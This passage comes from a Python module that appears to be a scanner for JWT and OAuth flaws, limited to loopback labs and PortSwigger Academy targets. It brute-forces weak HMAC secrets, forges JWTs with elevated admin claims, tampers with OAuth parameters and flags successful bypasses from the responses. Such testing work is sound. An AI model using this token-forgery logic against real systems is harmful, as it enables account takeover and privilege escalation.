            variant_models.append(
                JwtOauthVariant(
                    variant_id=variant_id,
                    label=v_label,
                    mutations=[mut],
                    body_preview=f"{param_name} -> {v_label}",
                    content_type=ct,
                    expected_signal=expected_signal,
                )
            )
        return (
            JwtOauthActiveCandidate(
                candidate_id=f"{bug_type}-1",
                bug_type=bug_type,
                label=label,
                reason=reason,
                mutations=[v.mutations[0] for v in variant_models],
                variants=variant_models,
                body_preview=variant_models[0].body_preview,
                expected_signal=expected_signal,
                source_logic_ids=logic_ids,
                hypothesis=hypothesis,
            ),
            variants,
        )

    def _record(self, plan_id: str, candidate_id: str) -> _PlanRecord:
        now = time.time()
        with self._lock:
            candidates = self._plans.get(plan_id)
            if candidates is None:
                raise JwtOauthActiveError(
                    "JWT_OAUTH_ACTIVE_PLAN_NOT_FOUND",
                    "JWT/OAuth active plan was not found.",
                )
            record = candidates.get(candidate_id)
            if record is None:
                raise JwtOauthActiveError(
                    "JWT_OAUTH_ACTIVE_CANDIDATE_NOT_FOUND",
                    "Selected JWT/OAuth active candidate was not found.",
                )
            if record.expires_at < now:
                self._plans.pop(plan_id, None)
                raise JwtOauthActiveError(
                    "JWT_OAUTH_ACTIVE_PLAN_EXPIRED",
                    "JWT/OAuth active plan has expired.",
                )
            return record

    def _expire_plans_locked(self, now: float) -> None:
        self._plans = {
            pid: recs
            for pid, recs in self._plans.items()
            if any(rec.expires_at >= now for rec in recs.values())
        }

    @staticmethod
    def _validate_target(transaction: HttpTransaction) -> None:
        if not is_loopback_or_academy(transaction.request.url):
            raise JwtOauthActiveError(
                "JWT_OAUTH_ACTIVE_LOCAL_ONLY",
                "JWT/OAuth active testing supports loopback lab and PortSwigger Academy targets only.",
            )


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _b64url_decode(segment: str) -> bytes | None:
    if not segment:
        return None
    padded = segment + "=" * (-len(segment) % 4)
    try:
        return base64.urlsafe_b64decode(padded.encode("ascii"))
    except ValueError:
        return None


def _hmac_digestmod(alg: str):
    return {
        "HS256": hashlib.sha256,
        "HS384": hashlib.sha384,
        "HS512": hashlib.sha512,
    }.get(alg.upper())


def _discover_weak_hmac_secret(token: JwtTokenObservation) -> str | None:
    alg = str(token.header.get("alg", "")).upper()
    digestmod = _hmac_digestmod(alg)
    if digestmod is None:
        return None
    parts = token.raw_token.split(".")
    if len(parts) != 3 or not parts[2]:
        return None
    sig_bytes = _b64url_decode(parts[2])
    if sig_bytes is None:
        return None
    signing_input = f"{parts[0]}.{parts[1]}".encode("ascii")
    for secret in _COMMON_WEAK_HMAC_SECRETS:
        expected = hmac.new(secret.encode("utf-8"), signing_input, digestmod).digest()
        if hmac.compare_digest(expected, sig_bytes):
            return secret
    return None


def _build_jwt(header: dict, payload: dict, *, signature: bytes) -> str:
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    s = _b64url_encode(signature) if signature else ""
    return f"{h}.{p}.{s}"


def _build_jwt_raw_sig(header: dict, payload: dict, raw_sig: str) -> str:
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    return f"{h}.{p}.{raw_sig}"


def _sign_hmac(header: dict, payload: dict, secret: bytes, alg: str = "HS256") -> str:
    digestmod = _hmac_digestmod(alg) or hashlib.sha256
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8"))
    signing_input = f"{h}.{p}".encode("ascii")
    sig = hmac.new(secret, signing_input, digestmod).digest()
    return f"{h}.{p}.{_b64url_encode(sig)}"


def _sign_hs256(header: dict, payload: dict, secret: bytes) -> str:
    return _sign_hmac(header, payload, secret, "HS256")


def _elevated_payload(payload: dict[str, object]) -> dict[str, object]:
    updated = dict(payload)
    if "role" in updated:
        updated["role"] = "admin"
    if "roles" in updated and isinstance(updated["roles"], list):
        updated["roles"] = ["admin"]
    if "admin" in updated:
        updated["admin"] = True
    if "is_admin" in updated:
        updated["is_admin"] = True
    if "isAdmin" in updated:
        updated["isAdmin"] = True
    if "sub" in updated and str(updated["sub"]).lower() not in {
        "admin",
        "administrator",
    }:
        updated["sub"] = "administrator"
    if not any(k in updated for k in ("role", "roles", "admin", "is_admin", "isAdmin")):
        updated["role"] = "admin"
        updated["sub"] = "administrator"
    return updated


def _replace_jwt_in_request(
    transaction: HttpTransaction, token: JwtTokenObservation, new_jwt: str
) -> tuple[str, str, list[tuple[str, str]], str, str]:
    req = transaction.request
    headers = copy_request_headers(req)
    url = req.url
    body = req.body or ""
    ct = media_type(header_entries(req)) or "application/json"

    if token.source_kind == "header":
        replaced = []
        for name, value in headers:
            if name.lower() == token.field_name.lower() and token.raw_token in value:
                replaced.append((name, value.replace(token.raw_token, new_jwt, 1)))
            else:
                replaced.append((name, value))
        headers = replaced
    elif token.source_kind == "cookie":
        replaced = []
        for name, value in headers:
            if name.lower() == "cookie" and token.raw_token in value:
                replaced.append((name, value.replace(token.raw_token, new_jwt, 1)))
            else:
                replaced.append((name, value))
        headers = replaced
    elif token.source_kind == "query":
        split = urlsplit(url)
        pairs = parse_qsl(split.query, keep_blank_values=True)
        new_pairs = [
            (k, new_jwt if k == token.field_name and token.raw_token in v else v)
            for k, v in pairs
        ]
        url = urlunsplit(
            (
                split.scheme,
                split.netloc,
                split.path,
                urlencode(new_pairs),
                split.fragment,
            )
        )
    elif token.source_kind == "json":
        obj = json.loads(body)
        obj[token.field_name] = new_jwt
        body = json.dumps(obj, separators=(",", ":"))
    elif token.source_kind == "form":
        pairs = parse_qsl(body, keep_blank_values=True)
        new_pairs = [
            (k, new_jwt if k == token.field_name and token.raw_token in v else v)
            for k, v in pairs
        ]
        body = urlencode(new_pairs)
    return req.method, url, headers, body, ct


def _mutate_oauth_param(
    transaction: HttpTransaction, param_name: str, new_value: str | None
) -> tuple[str, str, list[tuple[str, str]], str, str]:
    req = transaction.request
    headers = copy_request_headers(req)
    split = urlsplit(req.url)
    query_pairs = parse_qsl(split.query, keep_blank_values=True)
    body = req.body or ""
    ct = media_type(header_entries(req)) or "application/x-www-form-urlencoded"

    if any(k == param_name for k, _ in query_pairs) or req.method.upper() == "GET":
        if new_value is None:
            updated_pairs = [(k, v) for k, v in query_pairs if k != param_name]
        else:
            found = False
            updated_pairs = []
            for k, v in query_pairs:
                if k == param_name and not found:
                    updated_pairs.append((k, new_value))
                    found = True
                else:
                    updated_pairs.append((k, v))
            if not found:
                updated_pairs.append((param_name, new_value))
        url = urlunsplit(
            (
                split.scheme,
                split.netloc,
                split.path,
                urlencode(updated_pairs),
                split.fragment,
            )
        )
        return req.method, url, headers, body, ct

    if body.strip().startswith("{") or ct == "application/json":
        obj = json.loads(body) if body.strip() else {}
        if isinstance(obj, dict):
            if new_value is None:
                obj.pop(param_name, None)
            else:
                obj[param_name] = new_value
            body = json.dumps(obj, separators=(",", ":"))
        return req.method, req.url, headers, body, ct

    form_pairs = parse_qsl(body, keep_blank_values=True)
    if new_value is None:
        updated_form = [(k, v) for k, v in form_pairs if k != param_name]
    else:
        found = False
        updated_form = []
        for k, v in form_pairs:
            if k == param_name and not found:
                updated_form.append((k, new_value))
                found = True
            else:
                updated_form.append((k, v))
        if not found:
            updated_form.append((param_name, new_value))
    body = urlencode(updated_form)
    return req.method, req.url, headers, body, ct


def _evaluate_response(
    bug_type: str,
    variant: _VariantRecord,
    baseline: httpx.Response,
    mutated: httpx.Response,
) -> tuple[bool, list[str], str]:
    signals: list[str] = [
        f"baseline_status={baseline.status_code}",
        f"mutated_status={mutated.status_code}",
    ]
    mut_text = mutated.text
    base_text = baseline.text

    if bug_type == "oauth_redirect_uri_bypass":
        location = mutated.headers.get("location", "")
        if (
            mutated.status_code in {301, 302, 303, 307, 308}
            and variant.target_marker in location
        ):
            signals.append("redirect_to_untrusted_uri")
            return (
                True,
                signals,
                f"Authorization endpoint redirected (HTTP {mutated.status_code}) to untrusted redirect_uri marker '{variant.target_marker}'.",
            )
        return (
            False,
            signals,
            "Untrusted redirect_uri was rejected and did not redirect to the attacker marker.",
        )

    if bug_type == "oauth_missing_state_csrf":
        if _is_error_response(mutated):
            return (
                False,
                signals,
                "Endpoint rejected the OAuth request when state was missing or mismatched.",
            )
        loc = mutated.headers.get("location", "")
        has_success = (
            mutated.status_code == 200 and _looks_authenticated_success(mut_text)
        ) or (
            mutated.status_code in {301, 302, 303, 307, 308}
            and (
                "code=" in loc
                or "session" in mutated.headers.get("set-cookie", "").lower()
            )
        )
        if has_success:
            signals.append("oauth_accepted_without_valid_state")
            return (
                True,
                signals,
                "OAuth callback/authorization succeeded without a valid per-session state parameter.",
            )
        return (
            False,
            signals,
            "No OAuth session or code issuance signal was observed without valid state.",
        )

    if bug_type == "oauth_code_pkce_replay":
        if _is_error_response(mutated):
            return (
                False,
                signals,
                "Token endpoint rejected the request without a valid PKCE verifier or code replay.",
            )
        if mutated.status_code == 200 and (
            "access_token" in mut_text
            or "id_token" in mut_text
            or _looks_authenticated_success(mut_text)
        ):
            signals.append("token_issued_on_pkce_bypass_or_replay")
            return (
                True,
                signals,
                "Token/callback endpoint issued credentials without valid PKCE verification or on code replay.",
            )
        return (
            False,
            signals,
            "No token issuance occurred on PKCE omission or code replay.",
        )

    if bug_type == "oauth_scope_client_trust":
        if _is_error_response(mutated):
            return False, signals, "Elevated scope was rejected by the OAuth endpoint."
        loc = mutated.headers.get("location", "")
        if (
            "admin" in (mut_text + " " + loc).lower()
            and "admin" not in base_text.lower()
        ):
            signals.append("elevated_scope_reflected")
            return (
                True,
                signals,
                "OAuth response granted elevated 'admin' scope not present in baseline.",
            )
        return False, signals, "Elevated scope was not granted."

    # JWT checks: alg_none, unverified_signature, weak_hmac, header_injection, claim_validation
    if _is_error_response(mutated):
        return (
            False,
            signals,
            f"Endpoint rejected the mutated JWT with HTTP {mutated.status_code}.",
        )
    base_loc = baseline.headers.get("location", "").lower()
    mut_loc = mutated.headers.get("location", "").lower()
    if (
        mutated.status_code in {302, 303, 307}
        and "/admin" in mut_loc
        and "/login" not in mut_loc
        and (baseline.status_code in {401, 403} or "/login" in base_loc)
    ):
        signals.append("jwt_bypass_redirect_accepted")
        return (
            True,
            signals,
            f"Endpoint accepted mutated JWT ({variant.label}) and redirected to admin location ({mutated.status_code}).",
        )
    if mutated.status_code == 200 and _looks_authenticated_success(mut_text):
        elevation_pattern = (
            r'"role"\s*:\s*"admin"|"is_admin"\s*:\s*true|"admin"\s*:\s*true'
            r'|"sub"\s*:\s*"admin(?:istrator)?"'
            r"|admin panel|your username is:\s*administrator|congratulations, you solved|/admin/delete"
        )
        elevated_in_mut = bool(re.search(elevation_pattern, mut_text, re.I))
        elevated_in_base = bool(re.search(elevation_pattern, base_text, re.I))
        if (
            baseline.status_code in {401, 403}
            or (baseline.status_code in {302, 303, 307} and "/login" in base_loc)
            or (elevated_in_mut and not elevated_in_base)
        ):
            signals.append("jwt_bypass_accepted")
            return (
                True,
                signals,
                f"Endpoint accepted mutated JWT ({variant.label}) and returned privileged/authenticated state (HTTP 200).",
            )
        if (
            bug_type in {"jwt_alg_none", "jwt_claim_validation"}
            and mutated.status_code == 200
        ):
            signals.append("jwt_mutated_token_accepted")
            return (
                True,
                signals,
                f"Endpoint accepted {variant.label} with HTTP 200 instead of rejecting the insecure JWT.",
            )
    return (
        False,
        signals,
        "Mutated JWT did not produce an accepted bypass or privilege escalation.",
    )


def _is_error_response(response: httpx.Response) -> bool:
    if response.status_code >= 400:
        return True
    lowered = response.text.lower()
    if '"status":"error"' in lowered or '"error":' in lowered:
        return True
    return any(
        marker in lowered
        for marker in (
            "admin interface only available",
            "invalid jwt",
            "invalid signature",
            "unauthorized access",
        )
    )


def _looks_authenticated_success(body: str) -> bool:
    lowered = body.lower()
    return any(
        marker in lowered
        for marker in (
            '"status":"success"',
            '"status": "success"',
            '"access_token"',
            '"authenticated":true',
            '"authenticated": true',
            '"role":"admin"',
            '"role": "admin"',
            '"sub":',
            '"user":',
            "logged in",
            "admin panel",
            "your username is:",
            "congratulations, you solved",
        )
    )


def _request_evidence(
    method: str, url: str, headers: list[tuple[str, str]], body: str
) -> JwtOauthActiveRequestEvidence:
    safe_headers = []
    for name, value in headers:
        lname = name.lower()
        if lname in {"authorization", "cookie"}:
            safe_headers.append(f"{name}: [redacted]")
        elif lname == "content-type":
            safe_headers.append(f"{name}: {value}")
    return JwtOauthActiveRequestEvidence(
        method=method.upper(),
        url=_redact_url(url),
        content_type=next(
            (v for n, v in headers if n.lower() == "content-type"), "absent"
        ),
        body=_redact_body(body),
        relevant_headers=safe_headers,
    )


def _response_evidence(response: httpx.Response) -> JwtOauthActiveResponseEvidence:
    safe_headers = []
    for name, value in response.headers.items():
        if name.lower() in {"content-type", "location", "www-authenticate"}:
            safe_headers.append(f"{name}: {value[:160]}")
        elif name.lower() == "set-cookie":
            safe_headers.append("Set-Cookie: [redacted]")
    return JwtOauthActiveResponseEvidence(
        status_code=response.status_code,
        content_type=response.headers.get("content-type", "absent"),
        body=_redact_body(response.text[:1024]),
        relevant_headers=safe_headers,
    )


def _redact_url(url: str) -> str:
    split = urlsplit(url)
    pairs = parse_qsl(split.query, keep_blank_values=True)
    safe = [
        (
            k,
            "[redacted]"
            if any(s in k.lower() for s in ("token", "secret", "code"))
            else v,
        )
        for k, v in pairs
    ]
    return urlunsplit((split.scheme, split.netloc, split.path, urlencode(safe), ""))


def _redact_body(body: str) -> str:
    if not body:
        return ""
    text = re.sub(
        r"\beyJ[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{2,}\.[A-Za-z0-9_-]*\b",
        "[jwt-redacted]",
        body,
    )
    for key in _SENSITIVE:
        text = re.sub(
            rf'("{key}"\s*:\s*")[^"]*(")',
            r"\1[redacted]\2",
            text,
            flags=re.I,
        )
    return text[:1024]
